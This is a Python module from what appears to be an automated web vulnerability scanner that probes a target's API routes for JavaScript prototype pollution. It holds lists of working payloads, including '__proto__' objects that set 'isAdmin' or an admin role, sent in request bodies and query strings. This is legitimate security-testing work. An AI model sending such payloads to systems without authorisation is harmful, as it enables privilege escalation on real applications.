"""Prototype Pollution Analyzer — tests for JavaScript prototype chain manipulation."""

import json
from agents.analyzers.base_analyzer import BaseAnalyzer


class PrototypePollutionAnalyzer(BaseAnalyzer):
    name = "Prototype Pollution"
    category = "Prototype Pollution"

    async def should_run(self, attack_surface) -> bool:
        tech = attack_surface.tech_stack
        if isinstance(tech, dict):
            stack_str = json.dumps(tech).lower()
        else:
            stack_str = str(tech).lower()
        return any(t in stack_str for t in ["node", "express", "next", "react", "javascript", "js"])

    async def analyze(self, attack_surface, state, scan_id, target_url, email):
        client = await self.get_client()
        test_results = []

        pollution_payloads = [
            {"__proto__": {"polluted": "phantom-test"}},
            {"constructor": {"prototype": {"polluted": "phantom-test"}}},
            {"__proto__": {"isAdmin": True}},
            {"__proto__": {"role": "admin"}},
            {"__proto__": {"status": 200}},
            {"constructor": {"prototype": {"isAdmin": True}}},
        ]

        # Query string variants
        qs_payloads = [
            "__proto__[polluted]=phantom-test",
            "__proto__.polluted=phantom-test",
            "constructor[prototype][polluted]=phantom-test",
            "__proto__[isAdmin]=true",
        ]

        try:
            # Test JSON body pollution on POST endpoints
            for route in attack_surface.api_routes[:20]:
                path = route.get("path", "")
                method = route.get("method", "GET").upper()
                if method not in ("POST", "PUT", "PATCH"):
                    continue

                full_url = self.build_url(target_url, path)

                for payload in pollution_payloads[:4]:
                    await self.emit_attempt(scan_id, path, method, "Prototype Pollution",
                        json.dumps(payload))

                    resp = await self.safe_post(client, full_url, json=payload)
                    if not resp:
                        continue

                    body = resp.text.lower()
                    test_results.append({
                        "endpoint": path, "method": method,
                        "payload": json.dumps(payload),
                        "status": resp.status_code,
                        "body_snippet": body[:500],
                    })

                    # Check if pollution key appears in response
                    if "phantom-test" in body or "polluted" in body:
                        await self.add_finding(state,
                            "Prototype Pollution", "high",
                            path, method, json.dumps(payload),
                            f"Prototype pollution payload reflected in response — __proto__ manipulation accepted",
                            "CWE-1321", email)
                        break

                    # Check for server error (may indicate __proto__ processing)
                    if resp.status_code == 500:
                        test_results[-1]["note"] = "500 error may indicate __proto__ processing"

            # Test query string pollution on GET endpoints
            for ep in attack_surface.endpoints[:15]:
                path = ep.get("path", "/")
                full_url = self.build_url(target_url, path)

                for qs in qs_payloads:
                    test_url = f"{full_url}?{qs}"
                    await self.emit_attempt(scan_id, path, "GET", "Prototype Pollution", qs)

                    resp = await self.safe_get(client, test_url)
                    if not resp:
                        continue

                    body = resp.text.lower()
                    test_results.append({
                        "endpoint": path, "method": "GET",
                        "payload": qs,
                        "status": resp.status_code,
                        "body_snippet": body[:500],
                    })

                    if "phantom-test" in body:
                        await self.add_finding(state,
                            "Prototype Pollution (Query String)", "high",
                            path, "GET", qs,
                            f"Prototype pollution via query string — polluted value in response",
                            "CWE-1321", email)
                        break

            await self.claude_analyze(scan_id, test_results, state, email)
        finally:
            await self.close_client()
